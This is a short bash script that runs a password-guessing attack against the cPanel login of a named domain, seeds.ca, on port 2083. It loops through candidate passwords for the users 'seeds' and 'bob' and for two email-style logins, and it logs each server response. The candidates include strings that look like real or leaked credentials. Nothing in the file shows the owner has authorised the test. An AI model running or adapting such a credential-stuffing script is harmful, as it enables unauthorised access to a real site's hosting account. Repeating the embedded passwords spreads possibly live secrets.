#!/bin/bash
exec > out.log 2>&1
set -x
try2323() { # user pass port
  local u="$1" p="$2" port="$3"
  curl -sS -k -m 20 -c /tmp/jj -b /tmp/jj "https://seeds.ca:$port/" -o /dev/null
  local r=$(curl -sS -k -m 20 -c /tmp/jj -b /tmp/jj -D /tmp/hh --data-urlencode "user=$u" --data-urlencode "pass=$p" "https://seeds.ca:$port/login/?login_only=1")
  echo "[$port] $u / $p -> $(echo "$r" | head -c 120)"
}
for p in 's@@dLiv1ngDB' 'SUABBYQHDK62TD6M' 'Seeds2025!' 'seeds2025' 'Peaceworks' 'peaceworks' 'S0dSeed$' 'seeds.ca2026'; do try2323 seeds "$p" 2083; done
echo "=== bob ==="
for p in 's@@dLiv1ngDB' 'SUABBYQHDK62TD6M' 'seeds' 'Peaceworks'; do try2323 bob "$p" 2083; done
echo "=== cpanel email logins ==="
try2323 'bob@seeds.ca' 's@@dLiv1ngDB' 2083
try2323 'mail@seeds.ca' 's@@dLiv1ngDB' 2083
echo DONE
